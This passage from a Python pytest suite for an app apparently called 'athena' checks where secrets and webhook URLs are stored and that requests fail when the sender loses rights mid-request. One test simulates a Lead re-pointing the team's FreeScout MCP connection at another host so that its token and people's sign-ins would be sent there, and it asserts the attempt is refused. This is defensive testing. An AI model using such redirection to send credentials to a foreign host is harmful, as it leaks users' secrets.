    (home / "athena.yaml").write_text(f"organization_id: t\ndata_dir: {home / 'data'}\nfeatures: {{accounts: true}}\n")
    athena = configured(home)
    athena.config_layer.save_model(provider="anthropic", api_key="lees-own-key", by=lee_of(athena))
    assert read_env_file(home / ".env")[SPARE] == "lees-own-key"


def test_a_webhook_address_in_an_override_that_leaves_its_type_out_goes_to_env(home):
    with (home / "athena.yaml").open("a") as f:
        f.write("connectors:\n  - {type: chat_webhook, name: team, url: 'https://hooks.example/old', enabled: false}\n")
    layer = configured(home).config_layer
    layer.save_raw(yaml.safe_dump({"connectors": [{"name": "team", "url": "https://hooks.example/T/B/fake"}]}), by=CLI)
    assert "https://hooks.example/T/B/fake" not in (home / "athena.override.yaml").read_text()
    assert load_config(home / "athena.yaml").connectors[0].settings["url"] == "https://hooks.example/T/B/fake"


def test_a_key_pasted_over_the_wizards_leaves_no_copy_of_the_old_one(wizard, home):
    wizard.config_layer.set_key("model.api_key_env", "fake-new-key", by=CLI)
    assert wizard.config_layer.effective().model.provider == "openrouter"
    assert WIZARD_KEY not in (home / ".env").read_text()


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
@pytest.mark.parametrize(("path", "data"), [("/settings/teams", {"name": "Ghosts"}), ("/settings/teams/{team}", {"delete": "1"}),
                                            ("/settings/teams/connectors/mm", {"team": "{team}"})])
def test_an_account_gone_while_its_form_arrives_changes_no_team(home, leaves_while_posting, how, path, data):
    (home / "athena.yaml").write_text(YAML.format(data=home / "data").replace(
        "accounts: true", "accounts: true, team_scope: true, connector_store: true"))
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    lead = signed_in(athena, "lee@example.com", "lead")
    lee = athena.accounts.by_email("lee@example.com").id
    team = athena.access.create_team("Desk", by=CLI)
    athena.connector_store.create(type="mattermost", name="mm", by=CLI, settings={"url": "https://mm.example.com"})
    try:
        token = token_of(lead)
        leaves_while_posting(lambda: gone(athena, lee, how))
        r = lead.post(path.format(team=team.id), data={"token": token, **{k: v.format(team=team.id) for k, v in data.items()}},
                      follow_redirects=False)
    finally:
        lead.__exit__(None, None, None)
    assert r.status_code == 403
    assert [t.name for t in athena.access.teams()] == ["Desk"]
    assert athena.connector_store.get("mm").record.shared_with_team_id is None


def test_a_lead_cannot_send_the_teams_freescout_token_or_peoples_sign_ins_to_another_address(home, monkeypatch):
    """Saving the team's freescout-mcp tests it at once, with the kept token, and people's own sign-ins go there too."""
    from athena import freescout_people as fsp

    asked: list[str] = []

    async def test_server(athena, *, by):
        asked.append(fsp.server(athena).url)
        return {"ok": True}

    monkeypatch.setattr(fsp, "test_server", test_server)
    monkeypatch.delenv(fsp.ENV_URL, raising=False)
    monkeypatch.delenv(fsp.ENV_TOKEN, raising=False)
    ours, theirs, path = "https://fs.example.com/mcp", "https://lee.example.net/mcp", "/settings/connections/freescout/people"
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    try:
        token = token_of(lead)

        def save(url: str, key: str = "") -> str:
            r = lead.post(path, data={"token": token, "url": url, "mcp_token": key}, follow_redirects=False)
            return r.headers["location"]

        assert "error=" in save(theirs, "l" * 40) and not fsp.server(athena).url  # the first address is an Admin's too
        fsp.save_server(athena, url=ours, token="a" * 40, by=CLI)
        for key in ("", "l" * 40):
            assert "error=" in save(theirs, key)
            assert (fsp.server(athena).url, fsp.server(athena).token) == (ours, "a" * 40)
        assert asked == []
        assert "people-saved" in save(ours, "b" * 40)  # a new token for the same address is a Lead's to save
        assert (fsp.server(athena).token, asked) == ("b" * 40, [ours])
        fsp.clear_server(athena, by=CLI)
        monkeypatch.setenv(fsp.ENV_URL, ours)
        monkeypatch.setenv(fsp.ENV_TOKEN, "e" * 40)
        assert "error=" in save(theirs) and asked == [ours]  # the operator's own token, from .env
    finally:
        lead.__exit__(None, None, None)


# ----- what the sender lost while a request was arriving -----------------------------------------------------------------


@pytest.fixture
def desk(home):
    """An install with an Admin (ada), a Lead (lee), a product and a case of it."""
    from athena.db import Case, Product

    (home / "athena.yaml").write_text(YAML.format(data=home / "data").replace("accounts: true", "accounts: true, product_onboarding: true"))
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    lead = signed_in(athena, "lee@example.com", "lead")
    with athena.db.session() as s:
        s.add(Product(slug="orbit", name="Orbit"))
        s.commit()
    product = athena.products.find("orbit")
    with athena.db.session() as s:
        s.add(Case(id="case_1", org_id="t", kind="customer", title="Held", status="new", product="Orbit", product_id=product.id))
        s.commit()
    yield athena, lead, product
    lead.__exit__(None, None, None)


def loses(athena: Athena, how: str) -> None:
    ada, lee = (athena.accounts.by_email(e).id for e in ("ada@example.com", "lee@example.com"))
    if how == "signed out":
        athena.accounts.revoke_sessions(lee, by=ada)
    elif how == "permission":
        off = {k: False for k in ("work_cases", "connections", "people", "knowledge") if k in athena.permissions.read()["lead"].perms}
        athena.permissions.save({"lead": {"perms": off}}, actor=athena.identity.get(ada))
    else:
        gone(athena, lee, how)


@pytest.mark.parametrize("how", ["deleted", "demoted", "signed out", "permission"])
@pytest.mark.parametrize("path", ["/api/cases/case_1/assign", "/api/chat", "/api/me/freescout", "/settings/connections/freescout/people/remove"])
def test_a_request_stops_when_its_sender_lost_the_right_while_it_arrived(desk, leaves_while_posting, path, how):
    athena, lead, _ = desk
    lee = athena.accounts.by_email("lee@example.com").id
    form = path.startswith("/settings")
    data = {"token": token_of(lead)} if form else {"user": lee, "email": "l@example.com", "password": "fake",
                                                   "messages": [{"role": "user", "parts": [{"type": "text", "text": "hi"}]}]}
    leaves_while_posting(lambda: loses(athena, how))
    r = lead.post(path, follow_redirects=False, **({"data": data} if form else {"json": data}))
    assert r.status_code == 403, r.text
    assert "while this was being sent" in r.text or "your account was removed" in r.text
    from athena.db import Case

    with athena.db.session() as s:
        assert s.get(Case, "case_1").assignee is None


def test_a_request_goes_through_when_its_sender_only_gained(desk, leaves_while_posting):
    athena, lead, _ = desk
    lee = athena.accounts.by_email("lee@example.com").id
    ada = athena.identity.get(athena.accounts.by_email("ada@example.com").id)
    athena.permissions.save({"lead": {"perms": {"people": False}}}, actor=ada)
    leaves_while_posting(lambda: athena.permissions.save({"lead": {"perms": {"people": True}}}, actor=ada))
    assert lead.post("/api/cases/case_1/assign", json={"user": lee}).status_code != 403


@pytest.mark.parametrize("path", ["auto-send", "title", "projects", "reset-password"])
def test_a_lead_changes_nobody_made_an_admin_while_the_form_arrived(desk, leaves_while_posting, path):
    athena, lead, _ = desk
    sam = athena.accounts.create(email="sam@example.com", name="Sam", role="engineer", by=CLI, password=PW, must_change=False)[0].id
    before = athena.accounts.get(sam)
    data = {"token": token_of(lead), "permitted": "on", "name": "Changed", "title": "Changed"}
    leaves_while_posting(lambda: athena.accounts.update(sam, by=CLI, role="admin"))
    r = lead.post(f"/settings/users/{sam}" + ("" if path == "title" else f"/{path}"), data=data, follow_redirects=False)
    after = athena.accounts.get(sam)
    assert r.status_code == 403, r.text
    assert (after.name, after.password_hash) == (before.name, before.password_hash)


def test_a_logo_found_on_a_slow_page_is_not_saved_for_someone_demoted_meanwhile(desk, monkeypatch):
    from types import SimpleNamespace

    from athena.web import products as web_products

    athena, lead, product = desk

    async def find_logo(*_a, **_k):
        loses(athena, "demoted")
        return SimpleNamespace(data=b"x", image_url="https://slow.example/logo.png")

    monkeypatch.setattr(web_products, "find_logo", find_logo)
    monkeypatch.setattr(web_products, "save_logo", lambda *_a: "logos/x.png")
    r = lead.post(f"/products/{product.id}/logo", follow_redirects=False,
                  data={"token": token_of(lead), "action": "find", "brand_guidelines_url": "https://slow.example"})
    assert r.status_code == 403 and not (athena.products.get(product.id).settings or {}).get("logo")


def test_files_after_the_one_being_read_are_not_added_for_someone_demoted_meanwhile(desk, monkeypatch):
    athena, lead, product = desk
    original, names = athena.sources.import_upload, []

    async def import_upload(product_id, name, *a, **k):
        names.append(name)
        entry = await original(product_id, name, *a, **k)
        loses(athena, "demoted")
        return entry

    monkeypatch.setattr(athena.sources, "import_upload", import_upload)
    r = lead.post("/knowledge/upload", data={"token": token_of(lead), "product_id": product.id}, follow_redirects=False,
                  files=[("files", ("one.md", b"# One\n\nfirst")), ("files", ("two.md", b"# Two\n\nsecond"))])
    assert r.status_code == 403 and names == ["one.md"]


def test_a_lead_neither_switches_nor_pins_the_operators_freescout_address(home, monkeypatch):
    from athena import freescout_people as fsp

    ours, env, moved = "https://fs.example.com/mcp", "https://old.example.com/mcp", "https://new.example.com/mcp"
    monkeypatch.setenv(fsp.ENV_URL, env)
    monkeypatch.setenv(fsp.ENV_TOKEN, "e" * 40)
    athena = configured(home)
    lead = signed_in(athena, "lee@example.com", "lead")
    lee = athena.accounts.by_email("lee@example.com").id
    try:
        fsp.save_server(athena, url=ours, token="a" * 40, by=CLI)
        r = lead.post("/settings/connections/freescout/people/remove", data={"token": token_of(lead)}, follow_redirects=False)
        assert "error=Only" in r.headers["location"] and fsp.server(athena).url == ours
    finally:
        lead.__exit__(None, None, None)
    fsp.clear_server(athena, by=CLI)
    fsp.save_server(athena, url=env, token="b" * 40, by=lee)
    assert fsp.server(athena).token == "b" * 40
    fsp.clear_server(athena, by=lee)  # back to .env's token, at the same address
    fsp.save_server(athena, url=env, by=lee)
    monkeypatch.setenv(fsp.ENV_URL, moved)
    assert fsp.server(athena).url == moved  # the operator's move counts
